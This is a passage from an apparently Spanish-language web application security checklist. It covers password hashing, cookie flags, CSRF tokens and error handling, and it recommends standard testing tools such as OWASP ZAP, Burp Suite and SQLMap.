   - **Authentication:** Hash de contraseñas con bcrypt, sesiones de servidor
   - **Session Management:** HttpOnly, Secure, SameSite flags
   - **CSRF Protection:** Tokens únicos y no predecibles
   - **Error Handling:** No revelar detalles técnicos en mensajes de error

3. **Herramientas Recomendadas:**
   - OWASP ModSecurity para protección a nivel de servidor
   - OWASP ZAP para testing de vulnerabilidades
   - Burp Suite Community para análisis de seguridad
   - SQLMap para identificar SQLi
   - PHP CodeSniffer para detectar problemas de código

